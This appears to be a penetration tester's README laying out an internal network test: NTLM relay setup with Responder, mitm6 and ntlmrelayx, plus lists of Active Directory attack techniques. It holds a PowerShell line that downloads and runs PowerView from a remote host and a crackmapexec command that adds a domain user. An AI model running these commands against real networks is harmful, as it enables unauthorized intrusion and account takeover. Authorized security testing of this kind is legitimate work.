# baseline-testing
## Scripts | Tools | Techniques to Assist With 'all the things'

This page will serve as both a wiki/reference and script repo for all the things n' stuff.

## To Do:  
-decide on naming conventions  
-add wiki subpages for all baseline testing inclusions  
-deploy report writing platform (roadmap-completion: 11/15/19)  
-consider pushing this data into csv's and then django modules  
-additions to ipt script  
        <p>username enumeration  
                -kerbrute preauth (low detection, no lockout)  
                 -snmp  
                -RID cycling  
                -External sources (harvester, discover, linkedIn scraping, etc)  
        </p>
# Methodology | Order of Operations ##
##Start NMAP/Initial Recon Scan:
(Self Explanatory)

## Start relay attack:
1. Configure Responder.conf
2. Configure /etc/proxychains.conf
3. Enumerate SMB Signing Disabled Hosts
4. Start mitm6
5. Start Responder
6. Start ntlmrelayx
7. Continue to run until sockets build up then save sockets to file (socketslist).
        baseline-testing/mobile-unit/svcChk.sh 

Commands , Cheat-sheets, Techniques, and Baselines stuff  

**Privileged Service Account Query**  
IEX (New-Object Net.WebClient).DownloadString("http://10.0.0.0:8000/PowerView.ps1"); $m = Get-DomainUser -SPN | ?{$_.memberof -match 'Domain Admins'} ; 

**Attack/Exploit/Technique**   
Local Admin Account Reuse  
NTLM Relay  
Name Service Poisoning  
Eternal Red/SambaCry  
IPv6 Enabled  
Anonymous LDAP  
Search Directories For Passwords  
Search GPP for Passwords  
Review Web Services for Default Passwords  
Kerberoasting  
Constrained Delegation  
BloodHound  

**accomplished with msf**  
Eternal Blue  
Anonymous SMB  
Anonymous NFS  
Anonymous FTP  
Dangerous HTTP Methods  
WebDav Enabled  
SNMP Public Strings  
Default FTP , SSH, Telnet  
Bluekeep  

**creating domain admin**  
crackmapexec -d '' -u '' -p '' -X "net user /add username2019 'passwordsandthings'" /domain 10.0.0.0  

**lateral movements**  
DCOM  
WMI  
PSexec  

**Share Enumeration**  
Sharesearch  
msf  
smbclient  
smbmap  
crackmapexec  
